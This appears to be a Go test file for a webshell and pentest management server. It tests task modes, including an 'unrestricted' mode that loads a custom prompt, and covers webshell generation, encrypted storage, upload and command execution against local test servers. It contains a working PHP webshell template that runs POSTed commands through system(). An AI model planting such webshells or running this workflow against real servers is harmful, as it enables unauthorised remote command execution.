package server

import (
	"bytes"
	"compress/flate"
	"context"
	"encoding/base64"
	"encoding/json"
	"io"
	"net/http"
	"net/http/httptest"
	"os"
	"path/filepath"
	"regexp"
	"strconv"
	"strings"
	"testing"

	"github.com/Arnoedxd/Arnoex/db"
	"github.com/Arnoedxd/Arnoex/webshell"
)

func TestTaskModeFilterIsolation(t *testing.T) {
	cases := []struct {
		mode, filter string
		want         bool
	}{
		{"pentest", "", true},
		{"shell", "", false},
		{"pentest", "pentest", true},
		{"shell", "shell", true},
		{"pentest", "shell", false},
		{"shell", "all", true},
		{"pentest", "all", true},
		{"", "", true},
		{"shell", "unrestricted", true},
		{"pentest", "unrestricted", false},
	}
	for _, tc := range cases {
		if got := taskModeMatches(tc.mode, tc.filter); got != tc.want {
			t.Errorf("taskModeMatches(%q, %q) = %v, want %v", tc.mode, tc.filter, got, tc.want)
		}
	}
}

func TestIsUnrestrictedTaskMode(t *testing.T) {
	m, err := NewManager(t.TempDir(), "")
	if err != nil {
		t.Fatalf("NewManager: %v", err)
	}
	defer m.Close()
	unrestricted, err := m.CreateTaskWithOptions("unrestricted work", "target http://203.0.113.20", db.TaskCreateOptions{Mode: "unrestricted"})
	if err != nil {
		t.Fatalf("create unrestricted task: %v", err)
	}
	normal, err := m.CreateTaskWithOptions("normal work", "target http://203.0.113.21", db.TaskCreateOptions{})
	if err != nil {
		t.Fatalf("create normal task: %v", err)
	}
	if unrestricted.Mode != db.TaskModeShell {
		t.Fatalf("alias mode not normalized: %q", unrestricted.Mode)
	}
	s := &Server{m: m}
	if !s.isUnrestrictedTask(unrestricted.ID) {
		t.Fatal("shell-mode task must enable the unrestricted layer")
	}
	if s.isUnrestrictedTask(normal.ID) {
		t.Fatal("regular task must not enable the unrestricted layer")
	}
}

func TestTaskPurgeSnapshotPinning(t *testing.T) {
	m, err := NewManager(t.TempDir(), "")
	if err != nil {
		t.Fatalf("NewManager: %v", err)
	}
	defer m.Close()
	t1, err := m.CreateTaskWithOptions("u1", "g1", db.TaskCreateOptions{Mode: "unrestricted"})
	if err != nil {
		t.Fatalf("task1: %v", err)
	}
	t2, err := m.CreateTaskWithOptions("u2", "g2", db.TaskCreateOptions{Mode: "unrestricted"})
	if err != nil {
		t.Fatalf("task2: %v", err)
	}
	dir := t.TempDir()
	p1 := filepath.Join(dir, "prompt-one.md")
	if err := os.WriteFile(p1, []byte("PROMPT-ONE"), 0o600); err != nil {
		t.Fatal(err)
	}
	t.Setenv("ARNOEX_UNRESTRICTED_PROMPT", p1)
	s := &Server{m: m}
	a := s.unrestrictedSettings(t1.ID)
	if a.Prompt != "PROMPT-ONE" || a.Revision() == "" {
		t.Fatalf("first settings = %q rev=%q", a.Prompt, a.Revision())
	}
	p2 := filepath.Join(dir, "prompt-two.md")
	if err := os.WriteFile(p2, []byte("PROMPT-TWO"), 0o600); err != nil {
		t.Fatal(err)
	}
	t.Setenv("ARNOEX_UNRESTRICTED_PROMPT", p2)
	// Same server cache keeps the pinned settings.
	if b := s.unrestrictedSettings(t1.ID); b.Prompt != "PROMPT-ONE" {
		t.Fatalf("cached settings changed: %q", b.Prompt)
	}
	// A fresh server instance simulates restart: task1 loads its snapshot.
	s2 := &Server{m: m}
	if c := s2.unrestrictedSettings(t1.ID); c.Prompt != "PROMPT-ONE" || !strings.HasPrefix(c.PromptSource, "snapshot:") {
		t.Fatalf("restart did not restore pinned snapshot: %q source=%q", c.Prompt, c.PromptSource)
	}
	// Task2 pins the new prompt.
	if d := s2.unrestrictedSettings(t2.ID); d.Prompt != "PROMPT-TWO" {
		t.Fatalf("new task did not pick up new prompt: %q", d.Prompt)
	}
	id, _ := strconv.ParseInt(t1.ID, 10, 64)
	snap, err := m.pg.GetTaskPurgeSnapshot(id)
	if err != nil || snap == nil || snap.Revision != a.Revision() || snap.Prompt != "PROMPT-ONE" {
		t.Fatalf("stored snapshot = %+v err %v", snap, err)
	}
}

func TestShellPayloadAEADTamperAndLegacy(t *testing.T) {
	m, err := NewManager(t.TempDir(), "")
	if err != nil {
		t.Fatalf("NewManager: %v", err)
	}
	defer m.Close()
	s := &Server{m: m}
	res, err := s.generateShellRecord(0, webshell.GenerateRequest{Preset: "php-eval", Password: "k"}, 0, "", true)
	if err != nil {
		t.Fatalf("generate: %v", err)
	}
	rec := res.Record
	if plain, derr := s.decodeShellPayload(rec); derr != nil || !strings.Contains(string(plain), "eval") {
		t.Fatalf("decode fresh record: plain=%d err=%v", len(plain), derr)
	}
	// Tampered ciphertext must fail authentication.
	tampered := *rec
	tampered.Payload = append([]byte(nil), rec.Payload...)
	if len(tampered.Payload) > 4 {
		tampered.Payload[len(tampered.Payload)-2] ^= 0x01
	}
	if _, derr := s.decodeShellPayload(&tampered); derr == nil {
		t.Fatal("tampered ciphertext must not decode")
	}
	// Checksum mismatch must be rejected.
	badsum := *rec
	badsum.PayloadSHA256 = strings.Repeat("0", 64)
	if _, derr := s.decodeShellPayload(&badsum); derr == nil {
		t.Fatal("checksum mismatch must not decode")
	}
	// Legacy flate+base64 payloads remain readable.
	var buf bytes.Buffer
	zw, _ := flate.NewWriter(&buf, flate.BestCompression)
	_, _ = zw.Write([]byte("legacy-payload-data"))
	_ = zw.Close()
	legacy := *rec
	legacy.Payload = []byte(base64.StdEncoding.EncodeToString(buf.Bytes()))
	legacy.PayloadEncoding = payloadEncodingLegacy
	legacy.PayloadSHA256 = ""
	plain, derr := s.decodeShellPayload(&legacy)
	if derr != nil || string(plain) != "legacy-payload-data" {
		t.Fatalf("legacy decode = %q err=%v", plain, derr)
	}
}

func TestShellGenerateRecordAndCustomTemplate(t *testing.T) {
	m, err := NewManager(t.TempDir(), "")
	if err != nil {
		t.Fatalf("NewManager: %v", err)
	}
	defer m.Close()
	s := &Server{m: m}

	res, err := s.generateShellRecord(7, webshell.GenerateRequest{Preset: "php-eval", Password: "k1"}, 0, "demo", true)
	if err != nil {
		t.Fatalf("generateShellRecord: %v", err)
	}
	if res.Record == nil || res.Record.ID <= 0 || res.Record.TaskID != 7 {
		t.Fatalf("record = %+v", res.Record)
	}
	if res.Record.Param != "k1" || res.Record.Protocol != webshell.ProtoRaw {
		t.Fatalf("record metadata = %+v", res.Record)
	}
	if res.Record.Filename != "php-eval.php" || !res.Record.HasPayload || len(res.Record.Payload) == 0 {
		t.Fatalf("record payload metadata = %+v", res.Record)
	}
	if res.Record.PayloadEncoding != payloadEncodingAEAD || len(res.Record.PayloadSHA256) != 64 {
		t.Fatalf("payload integrity metadata = enc %q sha %q", res.Record.PayloadEncoding, res.Record.PayloadSHA256)
	}
	if strings.Contains(string(res.Record.Payload), "<?php") || strings.Contains(string(res.Record.Payload), "eval") {
		t.Fatalf("stored payload must be non-plaintext: %q", res.Record.Payload)
	}
	data, err := s.decodeShellPayload(res.Record)
	if err != nil {
		t.Fatalf("decode payload: %v", err)
	}
	if got := sha256Hex(data); got != res.Record.PayloadSHA256 {
		t.Fatalf("sha256 mismatch: meta=%s got=%s", res.Record.PayloadSHA256, got)
	}
	if _, err := os.Stat(filepath.Join(m.dir, "keys", "webshell.key")); err != nil {
		t.Fatalf("payload key must live outside SQLite: %v", err)
	}
	if !strings.Contains(string(data), `$_POST['k1']`) {
		t.Fatalf("generated payload missing password placeholder: %s", data)
	}
	if res.Record.LocalPath != "" {
		t.Errorf("generated payload must not be written to disk: %s", res.Record.LocalPath)
	}
	if res.Path != "" {
		t.Errorf("generate response path should be empty when stored in DB: %q", res.Path)
	}
	if !strings.Contains(res.Preview, "eval") {
		t.Errorf("preview = %q", res.Preview)
	}

	tpl, err := m.pg.CreateWebShellTemplate(&db.WebShellTemplate{
		Name: "custom eval", Language: "php", Protocol: "raw", Param: "p", Content: `<?php system($_POST['{{password}}']); ?>`,
	})
	if err != nil {
		t.Fatalf("CreateWebShellTemplate: %v", err)
	}
	res, err = s.generateShellRecord(0, webshell.GenerateRequest{Password: "xyz"}, tpl.ID, "", true)
	if err != nil {
		t.Fatalf("generate from template: %v", err)
	}
	data, err = s.decodeShellPayload(res.Record)
	if err != nil {
		t.Fatalf("decode template payload: %v", err)
	}
	if !strings.Contains(string(data), `$_POST['xyz']`) {
		t.Fatalf("template was not rendered: %s", data)
	}
	if res.Record.TaskID != 0 {
		t.Errorf("standalone record task_id = %d", res.Record.TaskID)
	}
}

func TestShellHTTPGenerateAndListHandlers(t *testing.T) {
	m, err := NewManager(t.TempDir(), "")
	if err != nil {
		t.Fatalf("NewManager: %v", err)
	}
	defer m.Close()
	s := &Server{m: m}

	body := `{"preset":"php-base64","password":"abc","task_id":9,"name":"handler demo"}`
	r := httptest.NewRequest("POST", "/api/shell/webshells/generate", strings.NewReader(body))
	w := httptest.NewRecorder()
	s.shellGenerateWebShell(w, r)
	if w.Code != 201 {
		t.Fatalf("generate handler status = %d body=%s", w.Code, w.Body.String())
	}
	var out shellGenerateResponse
	if err := json.Unmarshal(w.Body.Bytes(), &out); err != nil {
		t.Fatalf("decode generate response: %v", err)
	}
	if out.Record == nil || out.Record.Name != "handler demo" || out.Record.TaskID != 9 {
		t.Fatalf("record = %+v", out.Record)
	}

	// List scoped to another task must not include it; task 9 must include it.
	req := httptest.NewRequest("GET", "/api/shell/webshells?task_id=9", nil)
	w = httptest.NewRecorder()
	s.shellListWebShells(w, req)
	var list struct {
		WebShells []*db.WebShell `json:"webshells"`
	}
	if err := json.Unmarshal(w.Body.Bytes(), &list); err != nil || len(list.WebShells) != 1 {
		t.Fatalf("listed = %+v err=%v", list.WebShells, err)
	}
	req = httptest.NewRequest("GET", "/api/shell/webshells?task_id=10", nil)
	w = httptest.NewRecorder()
	s.shellListWebShells(w, req)
	if err := json.Unmarshal(w.Body.Bytes(), &list); err != nil || len(list.WebShells) != 0 {
		t.Fatalf("task-10 list should be empty: %+v err=%v", list.WebShells, err)
	}
}

var rePHPExecB64 = regexp.MustCompile(`base64_decode\('([A-Za-z0-9+/=]+)'\)`)

// fakePHPExecShell mimics a raw PHP eval one-liner: it decodes the command from
// @system(base64_decode('...')) and echoes "ran:<cmd>".
func fakePHPExecShell(t *testing.T, param string) *httptest.Server {
	t.Helper()
	return httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		if r.Method != http.MethodPost {
			http.Error(w, "method", http.StatusMethodNotAllowed)
			return
		}
		if err := r.ParseForm(); err != nil {
			http.Error(w, err.Error(), http.StatusBadRequest)
			return
		}
		code := r.PostForm.Get(param)
		m := rePHPExecB64.FindStringSubmatch(code)
		if len(m) != 2 {
			http.Error(w, "unexpected code: "+code, http.StatusBadRequest)
			return
		}
		cmd, err := base64.StdEncoding.DecodeString(m[1])
		if err != nil {
			http.Error(w, "bad b64", http.StatusBadRequest)
			return
		}
		_, _ = io.WriteString(w, "ran:"+string(cmd))
	}))
}

func TestShellTestExecAndUploadLifecycle(t *testing.T) {
	m, err := NewManager(t.TempDir(), "")
	if err != nil {
		t.Fatalf("NewManager: %v", err)
	}
	defer m.Close()
	s := &Server{m: m}

	gen, err := s.generateShellRecord(11, webshell.GenerateRequest{Preset: "php-eval", Password: "k1"}, 0, "life", true)
	if err != nil {
		t.Fatalf("generateShellRecord: %v", err)
	}
	target := fakePHPExecShell(t, "k1")
	defer target.Close()

	rec := gen.Record
	rec.URL = target.URL + "/x.php"
	rec, err = m.pg.UpdateWebShell(rec)
	if err != nil {
		t.Fatalf("set URL: %v", err)
	}

	ping := s.testShellRecord(context.Background(), rec)
	if !ping.OK {
		t.Fatalf("ping failed: %+v", ping)
	}
	if !strings.Contains(ping.Output, "echo webshell_ping_ok") {
		t.Errorf("ping output = %q", ping.Output)
	}
	got, _ := m.pg.GetWebShell(rec.ID)
	if got == nil || got.Status != "connected" || got.LastCheck == nil {
		t.Fatalf("record after ping = %+v", got)
	}

	exec := s.execShellRecord(context.Background(), got, "whoami")
	if !exec.OK || !strings.Contains(exec.Output, "ran:whoami") {
		t.Fatalf("exec = %+v", exec)
	}
	if exec.Record == nil || exec.Record.Status != "connected" {
		t.Fatalf("exec record = %+v", exec.Record)
	}

	// Upload lifecycle: a real multipart receiver that verifies the shell file.
	var gotField, gotFilename, gotContent string
	up := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		mr, err := r.MultipartReader()
		if err != nil {
			http.Error(w, err.Error(), http.StatusBadRequest)
			return
		}
		for {
			p, err := mr.NextPart()
			if err == io.EOF {
				break
			}
			if err != nil {
				http.Error(w, err.Error(), http.StatusBadRequest)
				return
			}
			if p.FormName() == "file" {
				data, _ := io.ReadAll(p)
				gotField, gotFilename, gotContent = p.FormName(), p.FileName(), string(data)
			}
		}
		_, _ = io.WriteString(w, "uploaded-ok")
	}))
	defer up.Close()

	upRes := s.uploadShellFile(context.Background(), got, shellUploadAPIRequest{URL: up.URL + "/upload.php"})
	if !upRes.OK || upRes.Status != 200 || !strings.Contains(upRes.Body, "uploaded-ok") {
		t.Fatalf("upload = %+v", upRes)
	}
	if gotField != "file" || gotFilename != "php-eval.php" || !strings.Contains(gotContent, "eval") {
		t.Fatalf("upload received field=%q filename=%q content=%q", gotField, gotFilename, gotContent)
	}
	if upRes.Record == nil || upRes.Record.Status != "uploaded" || !strings.Contains(upRes.Record.RemotePath, "/upload.php") {
		t.Fatalf("record after upload = %+v", upRes.Record)
	}

	// Paths outside the data directory must be refused before any upload.
	outside := s.uploadShellFile(context.Background(), got, shellUploadAPIRequest{URL: up.URL, LocalPath: string(os.PathSeparator) + "etc" + string(os.PathSeparator) + "passwd"})
	if outside.OK || !strings.Contains(outside.Error, "local_path") {
		t.Fatalf("outside path should be refused: %+v", outside)
	}
}

func TestShellExecErrorHandling(t *testing.T) {
	m, err := NewManager(t.TempDir(), "")
	if err != nil {
		t.Fatalf("NewManager: %v", err)
	}
	defer m.Close()
	s := &Server{m: m}
	rec, err := m.pg.CreateWebShell(&db.WebShell{TaskID: 1, Name: "nourl", Protocol: "raw"})
	if err != nil {
		t.Fatal(err)
	}
	if res := s.testShellRecord(context.Background(), rec); res.OK || res.Error == "" {
		t.Fatalf("test without URL = %+v", res)
	}
	if res := s.execShellRecord(context.Background(), rec, "id"); res.OK || res.Error == "" {
		t.Fatalf("exec without URL = %+v", res)
	}
	if res := s.execShellRecord(context.Background(), rec, ""); res.OK || res.Error == "" {
		t.Fatalf("exec empty command = %+v", res)
	}
	if res := s.uploadShellFile(context.Background(), rec, shellUploadAPIRequest{URL: "http://127.0.0.1:1"}); res.OK || !strings.Contains(res.Error, "本地") {
		t.Fatalf("upload without local file = %+v", res)
	}
}
